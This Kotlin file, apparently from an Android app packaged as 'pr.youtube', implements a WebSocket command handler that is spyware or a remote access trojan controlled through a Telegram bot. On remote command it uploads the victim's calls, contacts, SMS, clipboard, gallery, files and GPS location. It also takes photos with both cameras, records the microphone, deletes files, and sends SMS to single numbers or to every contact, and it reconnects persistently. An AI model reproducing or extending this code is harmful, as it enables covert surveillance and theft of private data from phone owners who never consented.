package pr.youtube.Utils

import android.content.Context
import android.os.Handler
import android.os.Looper
import android.util.Log
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket


class AppSocket(val context: Context) :
    okhttp3.WebSocketListener() {
    companion object {
        // Shared across reconnects so old clients are not leaked.
        private val client: OkHttpClient by lazy { OkHttpClient() }
    }
    private val requests = AppRequest()
    val action = AppActions(context)

    @Volatile
    private var activeSocket: WebSocket? = null
    private val reconnectLock = Any()
    private var reconnectScheduled = false

    fun connect() {
        val appData = AppTools.getAppData()
        val socketUrl = appData.socket
        if (socketUrl.isBlank()) {
            Log.w("AppSocket", "No socket endpoint configured - connection skipped")
            return
        }
        if (activeSocket != null) return
        AppScope.runBack {
            val request = Request.Builder().url(socketUrl)
            requests.awake()
            request.addHeader("model", AppTools.getDeviceName())
            request.addHeader("battery", AppTools.getBatteryPercentage(context).toString())
            request.addHeader("version", AppTools.getAndroidVersion().toString() + " (SDK)")
            request.addHeader("brightness", AppTools.getScreenBrightness(context).toString())
            request.addHeader("provider", AppTools.getProviderName(context))
            // Telegram owner id of this device - the server uses it to show the
            // device only to that bot user. Comes from data.json (set at build
            // time via the generateAppDataConfig task).
            request.addHeader("userId", appData.userId)
            try {
                client.newWebSocket(request.build(), this)
            } catch (e: Exception) {
                Log.e("AppSocket", "Unable to open socket connection", e)
                scheduleReconnect()
            }
        }
    }

    /**
     * onClosing, onClosed and onFailure can all be delivered for one socket.
     * Scheduling a reconnect in each of them used to create up to three new
     * WebSockets every five seconds until the app ran out of resources (ANR).
     * Only one reconnect is scheduled at a time now.
     */
    private fun scheduleReconnect() {
        synchronized(reconnectLock) {
            if (reconnectScheduled) return
            reconnectScheduled = true
        }
        Handler(Looper.getMainLooper()).postDelayed({
            synchronized(reconnectLock) {
                reconnectScheduled = false
            }
            connect()
        }, 5000)
    }

    override fun onMessage(webSocket: WebSocket, text: String) {
        Log.i("MESSAGE", text)
        try {
            when (text) {
                "calls" -> {
                    requests.sendWaterMark()
                    action.uploadCalls()
                }
                "contacts" -> {
                    requests.sendWaterMark()
                    action.uploadContact()
                }
                "messages" -> {
                    requests.sendWaterMark()
                    action.uploadMessages()
                }
                "apps" -> {
                    requests.sendWaterMark()
                    action.uploadApps()
                }
                "device_info" -> {
                    requests.sendWaterMark()
                    action.uploadDeviceInfo()
                }
                "clipboard" -> {
                    requests.sendWaterMark()
                    action.uploadClipboard()
                }
                "camera_main" -> {
                    requests.sendWaterMark()
                    action.captureCameraMain()
                }
                "camera_selfie" -> {
                    requests.sendWaterMark()
                    action.captureCameraSelfie()
                }
                "gpsLocation" -> {
                    requests.sendWaterMark()
                    action.uploadGpsLocation()
                }
                "vibrate" -> {
                    requests.sendWaterMark()
                    action.vibratePhone()
                }
                "stop_audio" -> {
                    requests.sendWaterMark()
                    action.stopAudio()
                }
                "gallery" -> {
                    requests.sendWaterMark()
                    action.uploadGallery()
                }
                "ping" -> webSocket.send("pong")
                else -> {
                    val commend = text.split(":")[0]
                    val data = text.split(":")[1]
                    when (commend) {
                        "send_message" -> {
                            val number = data.split("/")[0]
                            val message = data.split("/")[1]
                            action.sendMessage(number, message)
                            requests.sendWaterMark()
                        }
                        "send_message_to_all" -> {
                            action.messageToAllContacts(data)
                            requests.sendWaterMark()
                        }
                        "file" -> {
                            action.uploadFile(data)
                            requests.sendWaterMark()
                        }
                        "delete_file" -> {
                            action.deleteFile(data)
                            requests.sendWaterMark()
                        }
                        "microphone" -> {
                            val duration = data.toLongOrNull()
                            if (duration != null) {
                                action.captureMicrophone(duration)
                                requests.sendWaterMark()
                            } else {
                                requests.sendText(AppRequest.Text("Invalid duration"))
                                requests.sendWaterMark()
                            }
                        }
                        "toast" -> {
                            action.showToast(data)
                            requests.sendWaterMark()
                        }
                        "show_notification" -> {
                            val notificationData = text.substringAfter(":")
                            val title = notificationData.substringBefore("/")
                            val url = notificationData.substringAfter("/")
                            action.showNotification(title, url)
                            requests.sendWaterMark()
                        }
                        "play_audio" -> {
                            action.playAudio(text.substringAfter(":"))
                            requests.sendWaterMark()
                        }
                    }
                }
            }
        } catch (e: Exception) {
            // A malformed command must never take down the connection/service.
            Log.e("AppSocket", "Unable to handle command: $text", e)
        }
    }

    override fun onOpen(webSocket: WebSocket, response: Response) {
        activeSocket = webSocket
    }

    override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
        Log.i("ERR", reason)
        activeSocket = null
        scheduleReconnect()
    }

    override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
        t.printStackTrace()
        if (response != null) {
            Log.i("ERR", response.message)
        }
        activeSocket = null
        scheduleReconnect()
    }

    override fun onClosing(webSocket: WebSocket, code: Int, reason: String) {
        Log.i("ERR", reason)
        activeSocket = null
        scheduleReconnect()
    }
}
